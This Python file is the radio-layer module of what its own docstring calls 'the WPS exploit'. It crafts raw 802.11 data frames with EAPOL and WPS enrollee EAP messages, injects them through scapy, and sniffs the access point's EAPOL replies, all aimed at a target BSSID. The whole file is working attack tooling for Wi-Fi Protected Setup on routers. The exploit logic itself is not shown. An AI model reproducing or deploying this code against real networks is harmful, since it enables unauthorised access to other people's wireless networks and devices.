#!/usr/bin/env python3
"""wps_tx.py — exact 802.11 / EAPOL radio layer for the WPS exploit.

Frame layout (taken from the reference capture):

  radiotap 8B: 00 00 08 00 00 00 00 00
  FC: 08 01  (data, toDS=1)   dur 00 00
  addr1=BSSID  addr2=STA  addr3=BSSID  seq 00 00
  LLC/SNAP: aa aa 03 00 00 00 88 8e
  EAPOL payload (version 2 on this firmware)

EAPOL-Start that actually worked: 02 01 00 00
"""
import socket
import struct
import time

from scapy.all import AsyncSniffer, Dot11, RadioTap, LLC, SNAP

RADIOTAP = bytes.fromhex("0000080000000000")
FC_TODS = bytes([0x08, 0x01])                  # data frame, toDS=1
LLC_SNAP = bytes.fromhex("aaaa03000000" "888e")


def tx_frame(dst: bytes, src: bytes, eapol: bytes) -> bytes:
    """Wrap an EAPOL payload into a full 802.11 data frame (radiotap + SNAP)."""
    return (RADIOTAP + FC_TODS + b"\x00\x00" + dst + src + dst
            + b"\x00\x00" + LLC_SNAP + eapol)


def eapol_start() -> bytes:
    return b"\x02\x01\x00\x00"


def eapol_eap(eap: bytes, ver: int = 1) -> bytes:
    """EAPOL type 0 (EAP). Enrollee responses use version 1 (reference capture)."""
    return bytes([ver, 0]) + struct.pack(">H", len(eap)) + eap


def eap_resp_identity(eap_id: int, identity: bytes = b"WFA-SimpleConfig-Enrollee") -> bytes:
    eap = b"\x02" + bytes([eap_id]) + struct.pack(">H", 5 + len(identity)) + b"\x01" + identity
    return eapol_eap(eap, ver=1)


def send(iface: str, dst: bytes, src: bytes, eapol: bytes):
    from scapy.all import sendp
    sendp(tx_frame(dst, src, eapol), iface=iface, verbose=0)


def send_eth(eth_frame: bytes, iface: str):
    """Send an ETH-shaped frame (built by the exploit's frame()) wrapped in 802.11+SNAP."""
    from scapy.all import sendp
    sendp(tx_frame(eth_frame[0:6], eth_frame[6:12], eth_frame[14:]),
          iface=iface, verbose=0)


class EapolSniffer:
    """Async sniffer of EAPOL frames addressed to `my_mac`; exposes raw payloads."""

    def __init__(self, iface: str, my_mac: str, bssid: str):
        self.iface, self.mac, self.bssid = iface, my_mac.lower(), bssid.lower()
        self.queue = []
        self.sn = AsyncSniffer(iface=iface, prn=self._prn, store=False)

    def _prn(self, p):
        try:
            if not p.haslayer(Dot11) or not p.haslayer(LLC):
                return
            snap = p[SNAP]
            if snap.code != 0x888E:
                return
            if (p[Dot11].addr1 or "").lower() != self.mac:
                return
            if (p[Dot11].addr2 or "").lower() != self.bssid:
                return
            self.queue.append(bytes(snap.payload))
        except Exception:
            pass

    def start(self):
        self.sn.start()

    def stop(self):
        try:
            self.sn.stop()
        except Exception:
            pass

    def drain(self):
        q, self.queue = self.queue, []
        return q


def parse_eapol(raw: bytes):
    """raw after SNAP -> parsed EAPOL fields. EAP-Request/Identity from the AP is 9 B."""
    if len(raw) < 9:
        return None
    eapol_ver, eapol_type = raw[0], raw[1]
    body = raw[4:]
    if eapol_type != 0 or len(body) < 5:
        return {"type": eapol_type}
    code, eid = body[0], body[1]
    etype = body[4] if len(body) > 4 else None
    return {"eapol_type": eapol_type, "code": code, "id": eid, "eap_type": etype,
            "raw": raw}
